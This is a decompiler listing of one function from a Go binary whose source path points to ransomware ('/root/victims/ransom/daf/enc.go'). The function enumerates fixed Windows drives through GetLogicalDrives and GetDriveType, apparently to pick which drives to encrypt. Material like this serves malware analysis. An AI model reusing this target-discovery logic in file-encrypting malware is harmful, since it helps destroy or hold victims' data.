
/* WARNING: Unknown calling convention */
/* Name: main.getLogicalDrives
   Start: 004dd260
   End: 004dd4a0 */

void main_getLogicalDrives(void)

{
  sdword extraout_EAX;
  windows_LazyDLL *extraout_RAX;
  windows_LazyProc *extraout_RAX_00;
  windows_LazyProc *extraout_RAX_01;
  windows_LazyProc *pwVar1;
  int extraout_RAX_02;
  undefined8 *extraout_RAX_03;
  undefined8 extraout_RAX_04;
  undefined8 extraout_RAX_05;
  int extraout_RAX_06;
  int extraout_RAX_07;
  int iVar2;
  undefined8 *extraout_RAX_08;
  int iVar3;
  uint extraout_RCX;
  uint extraout_RCX_00;
  uint uVar4;
  int iVar5;
  undefined8 extraout_RBX;
  uint uVar6;
  uint extraout_RBX_00;
  uint extraout_RBX_01;
  int *extraout_R11;
  undefined8 *extraout_R11_00;
  int unaff_R14;
  runtime__type *local_18 [2];
  
                    /* /root/victims/ransom/daf/enc.go:863 */
  while (local_18 <= *(runtime__type ***)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:863 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:865 */
                    /* {@url https://github.com/golang/sys/blob/v0.40.0/windows/dll_windows.go#L278}
                        */
  runtime_newobject(&datatype_Struct_windows_LazyDLL);
  (extraout_RAX->Name).__length = 0xc;
  (extraout_RAX->Name).__data = "kernel32.dll";
                    /* /root/victims/ransom/daf/enc.go:866 */
                    /* {@url https://github.com/golang/sys/blob/v0.40.0/windows/dll_windows.go#L270}
                        */
  runtime_newobject(&datatype_Struct_windows_LazyProc);
  pwVar1 = extraout_RAX_00;
  if (runtime_writeBarrier._0_4_ != 0) {
    runtime_gcWriteBarrier1();
    *extraout_R11 = (int)extraout_RAX;
    pwVar1 = extraout_RAX_01;
  }
  pwVar1->l = extraout_RAX;
  (pwVar1->Name).__length = 0x10;
  (pwVar1->Name).__data = "GetLogicalDrives";
                    /* /root/victims/ransom/daf/enc.go:868 */
  golang_org_x_sys_windows___LazyProc__Call(pwVar1,0,0,0);
                    /* /root/victims/ransom/daf/enc.go:869 */
  if (extraout_RAX_02 == 0) {
                    /* /root/victims/ransom/daf/enc.go:870 */
    runtime_newobject(&datatype_Array__1_string);
    extraout_RAX_03[1] = 3;
    *extraout_RAX_03 = "C:\\";
    return;
  }
  uVar4 = 0;
  uVar6 = 0;
  iVar2 = 0;
                    /* /root/victims/ransom/daf/enc.go:868 */
                    /* /root/victims/ransom/daf/enc.go:874 */
  for (iVar3 = 0; iVar3 < 0x1a; iVar3 = iVar3 + 1) {
                    /* /root/victims/ransom/daf/enc.go:875 */
    if (((dword)extraout_RAX_02 >> ((dword)iVar3 & 0x1f) & 1) != 0) {
                    /* /root/victims/ransom/daf/enc.go:880 */
                    /* /root/victims/ransom/daf/enc.go:874 */
                    /* /root/victims/ransom/daf/enc.go:880 */
                    /* /root/victims/ransom/daf/enc.go:876 */
      runtime_convT64(iVar3 + 0x41);
      local_18[0] = &datatype_Int_int;
      fmt_Sprintf("%c:\\",4,local_18,1,1);
                    /* /root/victims/ransom/daf/enc.go:877 */
      syscall_StringToUTF16Ptr(extraout_RAX_04,extraout_RBX);
      golang_org_x_sys_windows_GetDriveType(extraout_RAX_05);
                    /* /root/victims/ransom/daf/enc.go:879 */
      if (extraout_EAX == 3) {
                    /* /root/victims/ransom/daf/enc.go:880 */
        uVar6 = uVar6 + 1;
        if (uVar4 < uVar6) {
          runtime_growslice(iVar2,uVar6,uVar4,1,&datatype_String_string);
          iVar2 = extraout_RAX_06;
          uVar4 = extraout_RCX;
          uVar6 = extraout_RBX_00;
        }
        iVar5 = (uVar6 - 1) * 0x10;
        *(undefined8 *)(iVar2 + 8 + iVar5) = extraout_RBX;
        if (runtime_writeBarrier._0_4_ != 0) {
          runtime_gcWriteBarrier2();
          *extraout_R11_00 = extraout_RAX_04;
          extraout_R11_00[1] = *(undefined8 *)(extraout_RAX_07 + iVar5);
          iVar2 = extraout_RAX_07;
          uVar4 = extraout_RCX_00;
          uVar6 = extraout_RBX_01;
        }
        *(undefined8 *)(iVar2 + iVar5) = extraout_RAX_04;
      }
    }
                    /* /root/victims/ransom/daf/enc.go:874 */
  }
                    /* /root/victims/ransom/daf/enc.go:885 */
  if (uVar6 == 0) {
                    /* /root/victims/ransom/daf/enc.go:886 */
    runtime_newobject(&datatype_Array__1_string);
    extraout_RAX_08[1] = 3;
    *extraout_RAX_08 = "C:\\";
                    /* /root/victims/ransom/daf/enc.go:889 */
  }
  return;
}

